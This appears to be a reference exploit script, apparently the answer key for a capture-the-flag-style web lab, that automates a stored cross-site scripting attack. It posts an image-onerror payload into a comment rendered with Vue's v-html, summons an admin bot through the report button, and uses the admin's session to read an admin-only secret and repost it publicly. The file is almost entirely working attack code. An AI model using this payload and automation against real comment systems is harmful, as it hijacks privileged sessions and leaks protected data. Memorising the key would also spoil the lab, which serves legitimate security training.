#!/usr/bin/env python3
"""Reference exploit for lab 14 (Comments). Standard library only.

    python solve.py http://127.0.0.1:<port>

The thread renders each comment's body with Vue's `v-html`, so a stored comment can inject
live HTML into the page of anyone who views it. A plain `<script>` inserted this way does not
run in a production build, so the payload uses an image's `onerror` handler instead.

The flag is moderators-only: it is served by `GET /api/admin/secret` to an authenticated
admin session, and the admin's session cookie is HttpOnly, so it cannot be stolen directly.
Instead the payload runs in the moderator's own browser (via the "Report to a moderator"
button, which sends the admin bot to the thread), reads the flag through the admin's session
and posts it straight back as a new comment, which anyone can then read.

Prints {"main": "FLAG{...}"} on success and exits 0.
"""
import json
import re
import sys
import time
import urllib.error
import urllib.request
from urllib.parse import urlsplit

FLAG_RE = re.compile(r"FLAG\{[0-9a-f]+\}")

# A stored comment that, when rendered with v-html in the moderator's browser, reads the
# admin-only flag through the admin's session and posts it back as a new comment.
PAYLOAD = (
    '<img src=x onerror="'
    "fetch('/api/admin/secret').then(r =&gt; r.json()).then(d =&gt; "
    "fetch('/api/comments',{method:'POST',headers:{'Content-Type':'application/json'},"
    "body:JSON.stringify({author:'leaked',body:d.flag})}))"
    '">'
)


def public_host(base):
    """The host:port a participant's browser uses, mirroring the gateway's Host header.

    The gateway forwards the public host:port; here we reach the app directly by its network
    alias `p<port>`, so we reconstruct the public origin from that alias.
    """
    parts = urlsplit(base)
    host = parts.hostname or "127.0.0.1"
    m = re.fullmatch(r"p(\d+)", host)
    if m:
        return f"127.0.0.1:{m.group(1)}"
    return parts.netloc


def main():
    base = sys.argv[1].rstrip("/")
    host = public_host(base)
    headers = {"Host": host}

    def call(path, data=None):
        body = json.dumps(data).encode() if data is not None else None
        h = dict(headers)
        if body is not None:
            h["Content-Type"] = "application/json"
        req = urllib.request.Request(base + path, data=body,
                                     method="POST" if body is not None else "GET", headers=h)
        try:
            with urllib.request.urlopen(req, timeout=15) as r:
                return r.status, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.read()

    # 1. Store the malicious comment so it is on the thread the moderator will open.
    status, _ = call("/api/comments", {"author": "guest", "body": PAYLOAD})
    if status != 201:
        print(f"could not post the payload comment (HTTP {status})", file=sys.stderr)
        return 1

    # 2. Ask a moderator (the admin bot) to come and read the thread.
    status, raw = call("/api/report", {})
    try:
        visit = json.loads(raw)
        visit_id = visit["id"]
    except (ValueError, KeyError):
        print(f"report did not start a visit (HTTP {status}): {raw!r}", file=sys.stderr)
        return 1

    # 3. Wait for the moderator's visit to finish (bot start + login + ~5s dwell).
    deadline = time.monotonic() + 90
    while time.monotonic() < deadline:
        _, raw = call(f"/api/bot-status?id={visit_id}")
        try:
            state = json.loads(raw).get("state")
        except ValueError:
            state = None
        if state in ("done", "failed"):
            break
        time.sleep(1.5)

    # 4. The payload posted the flag back as a comment. Read it off the thread.
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        _, raw = call("/api/comments")
        try:
            comments = json.loads(raw)
        except ValueError:
            comments = []
        for c in comments:
            m = FLAG_RE.search(c.get("body", ""))
            if m:
                print(json.dumps({"main": m.group(0)}))
                return 0
        time.sleep(1.5)

    print("flag did not appear on the thread", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
